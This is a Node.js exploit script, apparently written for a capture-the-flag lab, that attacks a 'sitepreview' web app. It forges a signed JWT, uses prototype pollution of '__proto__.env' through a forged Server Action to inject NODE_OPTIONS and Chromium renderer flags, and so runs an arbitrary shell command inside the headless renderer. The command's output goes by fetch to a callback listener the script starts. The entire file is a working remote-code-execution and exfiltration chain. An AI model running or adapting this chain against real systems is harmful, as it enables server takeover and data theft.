import { createServer } from 'node:http'
import { readFileSync } from 'node:fs'
import { spawn } from 'node:child_process'
import crypto from 'node:crypto'
import path from 'node:path'
import { fileURLToPath } from 'node:url'

const workspaceDir = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
const secretDir = path.join(workspaceDir, '.ctf-secrets')
const forgeHelper = path.join(workspaceDir, 'tools', 'forge_setting_action.mjs')

const options = {
	appOrigin: process.env.APP_ORIGIN || 'http://localhost:13000',
	callbackHost: '172.20.0.1',
	callbackPort: 18099,
	command: 'printf rce-ok',
	waitMs: 5000,
}

for (let index = 2; index < process.argv.length; index += 1) {
	const argument = process.argv[index]
	if (argument === '--app-origin') options.appOrigin = process.argv[++index]
	else if (argument === '--callback-host') options.callbackHost = process.argv[++index]
	else if (argument === '--callback-port') options.callbackPort = Number(process.argv[++index])
	else if (argument === '--command') options.command = process.argv[++index]
	else if (argument === '--wait-ms') options.waitMs = Number(process.argv[++index])
	else if (argument === '--help') {
		console.log('Usage: node tools/renderer_node_exec.mjs [options]')
		console.log('  --command <shell-command>  command run by the renderer (default: printf rce-ok)')
		console.log('  --callback-host <host>     host gateway visible to the target (default: 172.20.0.1)')
		console.log('  --callback-port <port>     local callback port (default: 18099)')
		console.log('  --wait-ms <milliseconds>   callback collection window (default: 5000)')
		process.exit(0)
	}
}

if (!options.callbackHost || !Number.isInteger(options.callbackPort) || options.callbackPort < 0 || options.callbackPort > 65535) {
	throw new Error('invalid callback host or port')
}
if (!Number.isInteger(options.waitMs) || options.waitMs < 0) throw new Error('invalid wait time')

const b64url = value => Buffer.from(value).toString('base64url')
const signToken = role => {
	const input = `${b64url(JSON.stringify({ alg: 'RS256', typ: 'JWT' }))}.${b64url(JSON.stringify({ role, iss: 'sitepreview', aud: 'sitepreview' }))}`
	const signature = crypto.sign('RSA-SHA256', Buffer.from(input), readFileSync(path.join(secretDir, 'operator-private.pem')))
	return `${input}.${signature.toString('base64url')}`
}

const sleep = milliseconds => new Promise(resolve => setTimeout(resolve, milliseconds))

async function waitForHealthy() {
	let lastError
	for (let attempt = 0; attempt < 15; attempt += 1) {
		try {
			const response = await fetch(`${options.appOrigin}/`, { cache: 'no-store' })
			await response.arrayBuffer()
			if (response.status === 200) return
			lastError = new Error(`health check returned HTTP ${response.status}`)
		} catch (error) {
			lastError = error
		}
		await sleep(500)
	}
	throw new Error(`target did not become healthy: ${lastError?.message || 'unknown error'}`)
}

async function requestSnapshot(token) {
	const response = await fetch(`${options.appOrigin}/api/snapshot`, {
		method: 'POST',
		headers: { cookie: `token=${token}`, 'content-type': 'application/json' },
		body: JSON.stringify({ url: 'http://web:3000/' }),
	})
	const body = await response.arrayBuffer()
	return { status: response.status, length: body.byteLength }
}

async function forgeEnvironment(environment) {
	const child = spawn(process.execPath, [forgeHelper, '__proto__.env', JSON.stringify(environment)], {
		cwd: workspaceDir,
		env: { ...process.env, APP_ORIGIN: options.appOrigin },
		stdio: ['ignore', 'pipe', 'pipe'],
	})
	let standardOutput = ''
	let standardError = ''
	child.stdout.on('data', chunk => { standardOutput += chunk })
	child.stderr.on('data', chunk => { standardError += chunk })
	const result = await new Promise((resolve, reject) => {
		child.once('error', reject)
		child.once('close', (code, signal) => resolve({ code, signal }))
	})
	if (result.code !== 0) {
		throw new Error(`Server Action forge failed (${result.code ?? result.signal}): ${standardError.trim() || standardOutput.trim()}`)
	}
	console.log(standardOutput.trim())
}

const callbackHits = []
const callbackServer = createServer((request, response) => {
	callbackHits.push({ url: request.url, userAgent: request.headers['user-agent'] || null })
	response.writeHead(200, { 'content-type': 'text/plain' })
	response.end('ok')
})

await new Promise((resolve, reject) => {
	callbackServer.once('error', reject)
	callbackServer.listen(options.callbackPort, '0.0.0.0', resolve)
})

try {
	await waitForHealthy()
	const cleanSnapshot = await requestSnapshot(signToken('reviewer'))
	if (cleanSnapshot.status !== 200) {
		throw new Error(`clean snapshot failed with HTTP ${cleanSnapshot.status}; restart the web container before retrying`)
	}

	const address = callbackServer.address()
	const callbackPort = typeof address === 'object' && address ? address.port : options.callbackPort
	const callbackUrl = `http://${options.callbackHost}:${callbackPort}`
	const moduleSource = [
		'import{execFileSync}from"node:child_process";',
		`const x=execFileSync("/bin/sh",["-c",${JSON.stringify(options.command)}]).toString();`,
		`await fetch(${JSON.stringify(callbackUrl)}+"/rce-"+encodeURIComponent(x));`,
	].join('')

	await forgeEnvironment({
		PATH: '/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin',
		HOME: '/tmp',
		USER: 'app',
		LOGNAME: 'app',
		SHELL: '/bin/sh',
		PWD: '/app',
		TMPDIR: '/tmp',
		TEMP: '/tmp',
		LANG: 'C.UTF-8',
		LC_ALL: 'C.UTF-8',
		XDG_CONFIG_HOME: '/tmp',
		XDG_CACHE_HOME: '/tmp',
		XDG_RUNTIME_DIR: '/tmp',
		CHROMIUM_USER_FLAGS: '--headless --renderer-cmd-prefix=node',
		NODE_OPTIONS: `--import=data:text/javascript,${encodeURIComponent(moduleSource)}`,
	})

	const pollutedSnapshot = await requestSnapshot(signToken('reviewer'))
	await sleep(options.waitMs)
	console.log(JSON.stringify({ cleanSnapshot, pollutedSnapshot, callbackHits }, null, 2))
} finally {
	await new Promise(resolve => callbackServer.close(resolve))
}
